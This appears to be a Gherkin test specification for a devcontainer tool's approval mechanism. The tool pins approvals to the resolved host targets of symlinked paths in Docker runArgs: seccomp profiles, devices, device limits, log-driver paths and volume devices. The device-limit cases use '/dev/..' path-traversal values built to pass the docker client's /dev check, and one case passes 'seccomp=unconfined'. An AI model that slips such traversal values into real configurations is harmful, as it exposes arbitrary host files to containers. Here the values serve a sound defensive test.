  Scenario Outline: A run gives the approved place of a host file of a run argument
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And a local Engine API fixture that lists and removes containers by label
    And each clone's devcontainer.json and merged configuration hold "runArgs" as <arguments>, where ${localWorkspaceFolder} is that clone's own checkout root
    And in each clone shared is a link to <link>
    And the person approves the main clone at a terminal
    When itos-container runs in the clone with "run --project {main} -- true"
    Then it exits with code 0
    And the generated runArgs hold <generated>

    Examples:
      | arguments                                                                     | link         | generated                                                                          |
      | ["--label-file=${localWorkspaceFolder}/shared","--rm"]                        | "src/lib"    | "--label-file={the folder shared links to}" then "--rm"                            |
      | ["--label-file","${localWorkspaceFolder}/shared"]                             | "src/lib"    | "--label-file" then "{the folder shared links to}"                                 |
      | ["--security-opt=seccomp=${localWorkspaceFolder}/shared","--rm"]              | "src/lib"    | "--security-opt=seccomp={the folder shared links to}" then "--rm"                  |
      | ["--security-opt","seccomp=${localWorkspaceFolder}/shared"]                   | "{host}/one" | "--security-opt" then "seccomp={the folder shared links to}"                       |
      | ["--security-opt=seccomp:${localWorkspaceFolder}/shared"]                     | "src/lib"    | "--security-opt=seccomp:{the folder shared links to}"                              |
      | ["--security-opt","seccomp:${localWorkspaceFolder}/shared"]                   | "{host}/one" | "--security-opt" then "seccomp:{the folder shared links to}"                       |
      | ["--security-opt=seccomp:${localWorkspaceFolder}/shared"]                     | a host folder named "slice-102-host=one" | "--security-opt=seccomp={the folder shared links to}"                  |
      | ["--security-opt","seccomp:${localWorkspaceFolder}/shared"]                   | a host folder named "slice-102-host=one" | "--security-opt" then "seccomp={the folder shared links to}"           |
      | ["--security-opt=seccomp=${localWorkspaceFolder}/shared"]                     | a host folder named "slice-102-host=one" | "--security-opt=seccomp={the folder shared links to}"                  |
      | ["--security-opt=seccomp=unconfined","--security-opt","no-new-privileges","--security-opt=seccomp=${localWorkspaceFolder}/shared"] | "src/lib" | "--security-opt=seccomp=unconfined" then "--security-opt" then "no-new-privileges" then "--security-opt=seccomp={the folder shared links to}" |
      | ["--security-opt=seccomp=builtin","--security-opt=apparmor=docker-default","--security-opt=seccomp:${localWorkspaceFolder}/shared"] | "src/lib" | "--security-opt=seccomp=builtin" then "--security-opt=apparmor=docker-default" then "--security-opt=seccomp:{the folder shared links to}" |

  # The content of the file is not bound: an edit of it, by the person or by a workload, in place
  # leaves the approval matching, as it does for an env file (the first argument, a link that stays),
  # while a link of the file under test made to another file asks again. The host files are shared by
  # the clones, so the answer is each clone's approval status.
  @slice-102 @ID-APPROVAL-143 @local-engine-fixture
  Scenario Outline: A change of the content of a host file of a run argument keeps the approval
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And the host file "keep.x" is a link to "{host}/kept.x"
    And the host file "link.x" is a link to "{host}/one.x"
    And each clone's devcontainer.json and merged configuration bind the runArgs "--env-file={host}/keep.x" and "<argument>", where {root} is that clone's own checkout root
    And the person approves the main clone at a terminal
    When doctor inspects the main clone and the clone with "doctor --project {main} --json" after the edit "write other content to the host file "kept.x"" to the clone alone
    Then the clone's approval status named by "--project {main}" is "matching"
    When doctor inspects the main clone and the clone with "doctor --project {main} --json" after the edit "write other content to the host file "one.x"" to the clone alone
    Then the clone's approval status named by "--project {main}" is "matching"
    When doctor inspects the main clone and the clone with "doctor --project {main} --json" after the edit "make the host file "link.x" a link to "{host}/two.x"" to the clone alone
    Then the clone's approval status named by "--project {main}" is "changed"

    Examples:
      | argument                                        |
      | --label-file={host}/link.x                      |
      | --security-opt=seccomp={host}/link.x            |
      | --security-opt=seccomp:{host}/link.x            |
      | --log-opt=syslog-tls-ca-cert={host}/link.x      |
      | --log-opt=splunk-capath={host}/link.x           |

  # A device is a host place too, and the engine takes it as the kernel does, through links. The place on
  # the host is bound by where it really leads, as the first part of its value, in any of the forms the
  # engine reads: host, host:container, host:permissions and host:container:permissions, joined by "="
  # or as the next argument. The container place and the permissions are values in the runArgs and
  # change the fingerprint there. A device named by a vendor name (a CDI name) is no place.
  @slice-102 @ID-APPROVAL-144 @local-engine-fixture
  Scenario Outline: A link from a device to another place asks for a new approval
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And each clone's devcontainer.json and merged configuration hold "runArgs" as <arguments>, where ${localWorkspaceFolder} is that clone's own checkout root
    And in each clone shared is a link to <first>
    And the person approves the main clone at a terminal
    When doctor inspects the main clone and the clone with "doctor --project {main} --json"
    Then both inspections report the same fingerprint
    And the clone's approval status named by "--project {main}" is "matching"
    When doctor inspects the main clone and the clone with "doctor --project {main} --json" after the edit "make shared a link to <second>" to the clone alone
    Then the two fingerprints differ only at "/devcontainer/envFiles"
    And the clone's approval status named by "--project {main}" is "changed"

    Examples:
      | arguments                                                      | first        | second       |
      | ["--device=${localWorkspaceFolder}/shared"]                    | "{host}/one" | "{host}/two" |
      | ["--device","${localWorkspaceFolder}/shared"]                  | "src/lib"    | "src/other"  |
      | ["--device=${localWorkspaceFolder}/shared:/dev/xvdc"]          | "{host}/one" | "{host}/two" |
      | ["--device=${localWorkspaceFolder}/shared:r"]                  | "{host}/one" | "{host}/two" |
      | ["--device","${localWorkspaceFolder}/shared:/dev/xvdc:rw"]     | "gone/one"   | "gone/two"   |

  # A run gives the engine the real place of the device, with the place the device has in the container
  # and its permissions as the engine would have taken them from the value as written: the place in the
  # container is the written host place, cleaned, when the value names none (an explicit place keeps its
  # text, and the host place is read raw), and the permissions are rwm when it names none. A device that
  # is no link, or a vendor name, is left as written.
  @slice-102 @ID-APPROVAL-145 @local-engine-fixture
  Scenario Outline: A run gives the device its real place and keeps its place in the container and its permissions
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And a local Engine API fixture that lists and removes containers by label
    And each clone's devcontainer.json and merged configuration hold "runArgs" as <arguments>, where ${localWorkspaceFolder} is that clone's own checkout root
    And in each clone shared is a link to <link>
    And the person approves the main clone at a terminal
    When itos-container runs in the clone with "run --project {main} -- true"
    Then it exits with code 0
    And the generated runArgs hold <generated>

    Examples:
      | arguments                                                          | link         | generated                                                                          |
      | ["--device=${localWorkspaceFolder}/shared"]                        | "{host}/one" | "--device={the folder shared links to}:${localWorkspaceFolder}/shared:rwm"         |
      | ["--device","${localWorkspaceFolder}/shared"]                      | "{host}/one" | "--device" then "{the folder shared links to}:${localWorkspaceFolder}/shared:rwm"  |
      | ["--device=${localWorkspaceFolder}/src/../shared"]                 | "{host}/one" | "--device={the folder shared links to}:${localWorkspaceFolder}/shared:rwm"         |
      | ["--device=${localWorkspaceFolder}/src/../shared:/dev/xvdc"]       | "{host}/one" | "--device={the folder shared links to}:/dev/xvdc:rwm"                              |
      | ["--device=${localWorkspaceFolder}/shared:r"]                      | "{host}/one" | "--device={the folder shared links to}:${localWorkspaceFolder}/shared:r"           |
      | ["--device=${localWorkspaceFolder}/shared:/dev/xvdc:rw","--rm"]    | "src/lib"    | "--device={the folder shared links to}:/dev/xvdc:rw" then "--rm"                   |
      | ["--device=${localWorkspaceFolder}/plain:/dev/xvdc:rw","--device=${localWorkspaceFolder}/shared"] | "{host}/one" | "--device=${localWorkspaceFolder}/plain:/dev/xvdc:rw" then "--device={the folder shared links to}:${localWorkspaceFolder}/shared:rwm" |
      | ["--device=vendor.example/gpu=0","--device=${localWorkspaceFolder}/shared"]                      | "{host}/one" | "--device=vendor.example/gpu=0" then "--device={the folder shared links to}:${localWorkspaceFolder}/shared:rwm" |

  # The devices a limit names are host places in the same way, each value being the place, a colon and
  # the limit: --blkio-weight-device, --device-read-bps, --device-read-iops, --device-write-bps and
  # --device-write-iops. The docker client takes a place only below /dev/ and splits at the first colon,
  # so the cases spell the place "/dev/.." and a host place, which leads out of /dev without writing
  # anything there. The limit is not a place, and a limit of another value differs at runArgs.
  @slice-102 @ID-APPROVAL-146 @local-engine-fixture
  Scenario Outline: A link from a device with a limit to another place asks for a new approval
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And each clone's devcontainer.json and merged configuration bind "runArgs: <argument>", where {root} is that clone's own checkout root
    And the host file "limit.dev" is a link to <first>
    And the person approves the main clone at a terminal
    When doctor inspects the main clone and the clone with "doctor --project {main} --json"
    Then both inspections report the same fingerprint
    And the clone's approval status named by "--project {main}" is "matching"
    When doctor inspects the main clone and the clone with "doctor --project {main} --json" after the edit "make the host file "limit.dev" a link to <second>" to the clone alone
    And the clone's approval status named by "--project {main}" is "changed"

    Examples:
      | argument                                             | first             | second            |
      | --blkio-weight-device=/dev/..{host}/limit.dev:100    | "{host}/one.dev"  | "{host}/two.dev"  |
      | --device-read-bps=/dev/..{host}/limit.dev:1mb        | "{host}/one.dev"  | "{host}/two.dev"  |
      | --device-read-iops=/dev/..{host}/limit.dev:100       | "{host}/one.dev"  | "{host}/two.dev"  |
      | --device-write-bps=/dev/..{host}/limit.dev:1mb       | "{host}/one.dev"  | "{host}/two.dev"  |
      | --device-write-iops=/dev/..{host}/limit.dev:100      | "{host}/one.dev"  | "{host}/two.dev"  |

  # A run gives the engine the real place of such a device and the limit as written. A place that does
  # not lie below /dev/ is one the docker client refuses itself, at its own check: the run does not
  # judge it.
  @slice-102 @ID-APPROVAL-147 @local-engine-fixture
  Scenario Outline: A run gives the device of a limit its real place and keeps the limit
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And a local Engine API fixture that lists and removes containers by label
    And each clone's devcontainer.json and merged configuration bind "runArgs: <argument>", where {root} is that clone's own checkout root
    And the host file "limit.dev" is a link to "{host}/one.dev"
    And the person approves the main clone at a terminal
    When itos-container runs in the clone with "run --project {main} -- true"
    Then it exits with code 0
    And the generated runArgs hold <generated>

    Examples:
      | argument                                             | generated                                            |
      | --blkio-weight-device=/dev/..{host}/limit.dev:100    | "--blkio-weight-device={host}/one.dev:100"           |
      | --device-read-bps=/dev/..{host}/limit.dev:1mb        | "--device-read-bps={host}/one.dev:1mb"               |
      | --device-read-iops=/dev/..{host}/limit.dev:100       | "--device-read-iops={host}/one.dev:100"              |
      | --device-write-bps=/dev/..{host}/limit.dev:1mb       | "--device-write-bps={host}/one.dev:1mb"              |
      | --device-write-iops=/dev/..{host}/limit.dev:100      | "--device-write-iops={host}/one.dev:100"             |

  # The log driver options that name a host place, which the engine reads for the driver: the files
  # syslog-tls-ca-cert, syslog-tls-cert, syslog-tls-key and splunk-capath, and the path of a Unix socket
  # in syslog-address (unix:// or unixgram://) and in fluentd-address (unix://), whose URL syntax is
  # kept. They are bound by where they really lead, joined by "=" or as the next argument, a socket
  # address by the path the engine reads from the URL, decoded, without its query or fragment. The other
  # addresses (tcp, udp, tcp+tls, host:port) and the other options name no place.
  @slice-102 @ID-APPROVAL-148 @local-engine-fixture
  Scenario Outline: A link from a host place of a log option to another place asks for a new approval
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And each clone's devcontainer.json and merged configuration hold "runArgs" as <arguments>, where ${localWorkspaceFolder} is that clone's own checkout root
    And in each clone shared is a link to <first>
    And the person approves the main clone at a terminal
    When doctor inspects the main clone and the clone with "doctor --project {main} --json"
    Then both inspections report the same fingerprint
    And the clone's approval status named by "--project {main}" is "matching"
    When doctor inspects the main clone and the clone with "doctor --project {main} --json" after the edit "make shared a link to <second>" to the clone alone
    Then the two fingerprints differ only at "/devcontainer/envFiles"
    And the clone's approval status named by "--project {main}" is "changed"

    Examples:
      | arguments                                                                | first        | second       |
      | ["--log-opt=syslog-tls-ca-cert=${localWorkspaceFolder}/shared"]          | "{host}/one" | "{host}/two" |
      | ["--log-opt","syslog-tls-cert=${localWorkspaceFolder}/shared"]           | "src/lib"    | "src/other"  |
      | ["--log-opt=syslog-tls-key=${localWorkspaceFolder}/shared"]              | "{host}/one" | "{host}/two" |
      | ["--log-opt","splunk-capath=${localWorkspaceFolder}/shared"]             | "gone/one"   | "gone/two"   |
      | ["--log-opt=syslog-address=unix://${localWorkspaceFolder}/shared"]       | "{host}/one" | "{host}/two" |
      | ["--log-opt","syslog-address=unixgram://${localWorkspaceFolder}/shared"] | "src/lib"    | "src/other"  |
      | ["--log-opt=fluentd-address=unix://${localWorkspaceFolder}/shared"]      | "{host}/one" | "{host}/two" |
      | ["--log-opt","fluentd-address=unix://${localWorkspaceFolder}/shared"]    | "gone/one"   | "gone/two"   |
      | ["--log-opt=syslog-address=unix://${localWorkspaceFolder}/sh%61red"]     | "{host}/one" | "{host}/two" |
      | ["--log-opt=fluentd-address=unix://${localWorkspaceFolder}/shared?x=1#y"] | "src/lib"   | "src/other"  |
      | ["--log-opt","syslog-address=unixgram://${localWorkspaceFolder}/s%68ared"] | "{host}/one" | "{host}/two" |
      | ["--log-opt=syslog-address=UNIX://${localWorkspaceFolder}/shared"]       | "{host}/one" | "{host}/two" |
      | ["--log-opt","syslog-address=Unixgram:${localWorkspaceFolder}/shared"]   | "src/lib"    | "src/other"  |
      | ["--log-opt=syslog-address=unix:${localWorkspaceFolder}/shared"]         | "{host}/one" | "{host}/two" |
      | ["--log-opt=fluentd-address=UNIX://${localWorkspaceFolder}/shared"]      | "{host}/one" | "{host}/two" |

  # A run gives the engine the approved place in these options, the URL scheme kept as written and the
  # place written into the URL escaped (a space, "?", "#" and "%" among them), and leaves the addresses and options that name no place as written.
  @slice-102 @ID-APPROVAL-149 @local-engine-fixture
  Scenario Outline: A run gives the approved place of a host place of a log option
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And a local Engine API fixture that lists and removes containers by label
    And each clone's devcontainer.json and merged configuration hold "runArgs" as <arguments>, where ${localWorkspaceFolder} is that clone's own checkout root
    And in each clone shared is a link to <link>
    And the person approves the main clone at a terminal
    When itos-container runs in the clone with "run --project {main} -- true"
    Then it exits with code 0
    And the generated runArgs hold <generated>

    Examples:
      | arguments                                                                | link         | generated                                                                  |
      | ["--log-opt=syslog-tls-ca-cert=${localWorkspaceFolder}/shared"]          | "{host}/one" | "--log-opt=syslog-tls-ca-cert={the folder shared links to}"                |
      | ["--log-opt","syslog-tls-cert=${localWorkspaceFolder}/shared"]           | "src/lib"    | "--log-opt" then "syslog-tls-cert={the folder shared links to}"            |
      | ["--log-opt=syslog-tls-key=${localWorkspaceFolder}/shared"]              | "{host}/one" | "--log-opt=syslog-tls-key={the folder shared links to}"                    |
      | ["--log-opt","splunk-capath=${localWorkspaceFolder}/shared"]             | "{host}/one" | "--log-opt" then "splunk-capath={the folder shared links to}"              |
      | ["--log-opt=syslog-address=unix://${localWorkspaceFolder}/shared"]       | "{host}/one" | "--log-opt=syslog-address=unix://{the folder shared links to}"             |
      | ["--log-opt","syslog-address=unixgram://${localWorkspaceFolder}/shared"] | "src/lib"    | "--log-opt" then "syslog-address=unixgram://{the folder shared links to}"  |
      | ["--log-opt=fluentd-address=unix://${localWorkspaceFolder}/shared"]      | "{host}/one" | "--log-opt=fluentd-address=unix://{the folder shared links to}"            |
      | ["--log-opt","fluentd-address=unix://${localWorkspaceFolder}/shared"]    | "gone/one"   | "--log-opt" then "fluentd-address=unix://{the folder shared links to}"     |
      | ["--log-opt=syslog-address=unix://${localWorkspaceFolder}/shared"]       | a host folder named "slice-102-host a?b#c%d" | "--log-opt=syslog-address=unix://{the folder shared links to, escaped for a URL}" |
      | ["--log-opt=fluentd-address=unix://${localWorkspaceFolder}/sh%61red"]    | a host folder named "slice-102-host a?b#c%d" | "--log-opt=fluentd-address=unix://{the folder shared links to, escaped for a URL}" |
      | ["--log-opt","syslog-address=unixgram://${localWorkspaceFolder}/shared?x=1#y"] | a host folder named "slice-102-host one" | "--log-opt" then "syslog-address=unixgram://{the folder shared links to, escaped for a URL}" |
      | ["--log-opt=syslog-tls-key=${localWorkspaceFolder}/shared"]              | a host folder named "slice-102-host a?b#c%d" | "--log-opt=syslog-tls-key={the folder shared links to}" |
      | ["--log-opt=syslog-address=UNIX://${localWorkspaceFolder}/shared"]       | "{host}/one" | "--log-opt=syslog-address=UNIX://{the folder shared links to}" |
      | ["--log-opt","syslog-address=Unixgram:${localWorkspaceFolder}/shared"]   | "src/lib"    | "--log-opt" then "syslog-address=Unixgram:{the folder shared links to}" |
      | ["--log-opt=syslog-address=unix:${localWorkspaceFolder}/shared"]         | a host folder named "slice-102-host a?b#c%d" | "--log-opt=syslog-address=unix:{the folder shared links to, escaped for a URL}" |
      | ["--log-opt=fluentd-address=Unix://${localWorkspaceFolder}/shared"]      | "{host}/one" | "--log-opt=fluentd-address=Unix://{the folder shared links to}" |
      | ["--log-opt=syslog-address=tcp://logs.example:514","--log-opt=fluentd-address=localhost:24224","--log-opt=splunk-capath=${localWorkspaceFolder}/shared"] | "{host}/one" | "--log-opt=syslog-address=tcp://logs.example:514" then "--log-opt=fluentd-address=localhost:24224" then "--log-opt=splunk-capath={the folder shared links to}" |
      | ["--log-opt=syslog-address=udp://logs.example:514","--log-opt=tag=x","--log-opt=syslog-address=unix://${localWorkspaceFolder}/shared"] | "{host}/one" | "--log-opt=syslog-address=udp://logs.example:514" then "--log-opt=tag=x" then "--log-opt=syslog-address=unix://{the folder shared links to}" |

  # A volume of the local driver that mounts a host place through its device option, "volume-opt=device=",
  # whether the type is none with "o=bind" or a file system of a device, is a host place of --mount in
  # runArgs, bound by where it really leads. The remote file systems (nfs, cifs), whose device is no
  # place, the other volume drivers, and a device that names no place are left as written.
  @slice-102 @ID-APPROVAL-150 @local-engine-fixture
  Scenario Outline: A link from the device of a local volume to another place asks for a new approval
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And each clone's devcontainer.json and merged configuration hold "runArgs" as <arguments>, where ${localWorkspaceFolder} is that clone's own checkout root
    And in each clone shared is a link to <first>
    And the person approves the main clone at a terminal
    When doctor inspects the main clone and the clone with "doctor --project {main} --json"
    Then both inspections report the same fingerprint
    And the clone's approval status named by "--project {main}" is "matching"
    When doctor inspects the main clone and the clone with "doctor --project {main} --json" after the edit "make shared a link to <second>" to the clone alone
    Then the two fingerprints differ only at "/devcontainer/envFiles"
    And the clone's approval status named by "--project {main}" is "changed"

    Examples:
      | arguments                                                                                                                              | first        | second       |
      | ["--mount=type=volume,source=v,target=/opt/v,volume-opt=type=none,volume-opt=o=bind,volume-opt=device=${localWorkspaceFolder}/shared"] | "{host}/one" | "{host}/two" |
      | ["--mount","type=volume,source=v,target=/opt/v,volume-driver=local,volume-opt=type=none,volume-opt=o=bind,volume-opt=device=${localWorkspaceFolder}/shared"] | "src/lib" | "src/other" |
      | ["--mount=type=volume,source=v,target=/opt/v,volume-opt=type=ext4,volume-opt=device=${localWorkspaceFolder}/shared"]                   | "gone/one"   | "gone/two"   |
      | ["--mount=type=volume,source=v,target=/opt/v,volume-opt=device=${localWorkspaceFolder}/shared,volume-opt=type=none,volume-opt=o=bind"] | "{host}/one" | "{host}/two" |
      | ["--mount=type=volume,source=v,target=/opt/v,VOLUME-OPT=type=none,VOLUME-OPT=o=bind,VOLUME-OPT=device=${localWorkspaceFolder}/shared"] | "{host}/one" | "{host}/two" |
      | ["--mount=TYPE=volume,source=v,target=/opt/v,Volume-Driver=local,Volume-Opt=device=${localWorkspaceFolder}/shared,Volume-Opt=type=ext4"] | "src/lib" | "src/other" |

  # A run gives the engine the approved place in the device option, the other options as written, and
  # leaves the remote file systems, the other volume drivers and the devices that name no place as
  # written.
  @slice-102 @ID-APPROVAL-151 @local-engine-fixture
  Scenario Outline: A run gives the approved place of the device of a local volume
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And a local Engine API fixture that lists and removes containers by label
    And each clone's devcontainer.json and merged configuration hold "runArgs" as <arguments>, where ${localWorkspaceFolder} is that clone's own checkout root
    And in each clone shared is a link to <link>
    And the person approves the main clone at a terminal
    When itos-container runs in the clone with "run --project {main} -- true"
    Then it exits with code 0
    And the generated runArgs hold <generated>

    Examples:
      | arguments                                                                                                              | link         | generated                                                                                                     |
      | ["--mount=type=volume,source=v,target=/opt/v,volume-opt=type=none,volume-opt=o=bind,volume-opt=device=${localWorkspaceFolder}/shared"] | "{host}/one" | "--mount=type=volume,source=v,target=/opt/v,volume-opt=type=none,volume-opt=o=bind,volume-opt=device={the folder shared links to}" |
      | ["--mount","type=volume,source=v,target=/opt/v,volume-driver=local,volume-opt=type=ext4,volume-opt=device=${localWorkspaceFolder}/shared"] | "src/lib" | "--mount" then "type=volume,source=v,target=/opt/v,volume-driver=local,volume-opt=type=ext4,volume-opt=device={the folder shared links to}" |
      | ["--mount=type=volume,source=v,target=/opt/v,volume-opt=type=nfs,volume-opt=o=addr=nas.example,volume-opt=device=:/export","--mount=type=volume,source=w,target=/opt/w,volume-opt=type=none,volume-opt=o=bind,volume-opt=device=${localWorkspaceFolder}/shared"] | "{host}/one" | "--mount=type=volume,source=v,target=/opt/v,volume-opt=type=nfs,volume-opt=o=addr=nas.example,volume-opt=device=:/export" then "--mount=type=volume,source=w,target=/opt/w,volume-opt=type=none,volume-opt=o=bind,volume-opt=device={the folder shared links to}" |
      | ["--mount=type=volume,source=v,target=/opt/v,volume-opt=type=cifs,volume-opt=device=//nas.example/share","--mount=type=volume,source=w,target=/opt/w,volume-opt=type=none,volume-opt=o=bind,volume-opt=device=${localWorkspaceFolder}/shared"] | "{host}/one" | "--mount=type=volume,source=v,target=/opt/v,volume-opt=type=cifs,volume-opt=device=//nas.example/share" then "--mount=type=volume,source=w,target=/opt/w,volume-opt=type=none,volume-opt=o=bind,volume-opt=device={the folder shared links to}" |
      | ["--mount=type=volume,source=v,target=/opt/v,volume-driver=other,volume-opt=device=${localWorkspaceFolder}/shared","--mount=type=volume,source=w,target=/opt/w,volume-opt=type=none,volume-opt=o=bind,volume-opt=device=${localWorkspaceFolder}/shared"] | "{host}/one" | "--mount=type=volume,source=v,target=/opt/v,volume-driver=other,volume-opt=device=${localWorkspaceFolder}/shared" then "--mount=type=volume,source=w,target=/opt/w,volume-opt=type=none,volume-opt=o=bind,volume-opt=device={the folder shared links to}" |
      | ["--mount=type=volume,source=v,target=/opt/v,VOLUME-OPT=type=none,VOLUME-OPT=o=bind,VOLUME-OPT=device=${localWorkspaceFolder}/shared"] | "{host}/one" | "--mount=type=volume,source=v,target=/opt/v,VOLUME-OPT=type=none,VOLUME-OPT=o=bind,VOLUME-OPT=device={the folder shared links to}" |
      | ["--mount=TYPE=volume,source=v,target=/opt/v,Volume-Driver=local,Volume-Opt=device=${localWorkspaceFolder}/shared,Volume-Opt=type=ext4"] | "src/lib" | "--mount=TYPE=volume,source=v,target=/opt/v,Volume-Driver=local,Volume-Opt=device={the folder shared links to},Volume-Opt=type=ext4" |
      | ["--mount=type=volume,source=v,target=/opt/v,VOLUME-OPT=type=nfs,VOLUME-OPT=device=:/export","--mount=type=volume,source=w,target=/opt/w,volume-opt=type=none,volume-opt=o=bind,VOLUME-OPT=device=${localWorkspaceFolder}/shared"] | "{host}/one" | "--mount=type=volume,source=v,target=/opt/v,VOLUME-OPT=type=nfs,VOLUME-OPT=device=:/export" then "--mount=type=volume,source=w,target=/opt/w,volume-opt=type=none,volume-opt=o=bind,VOLUME-OPT=device={the folder shared links to}" |
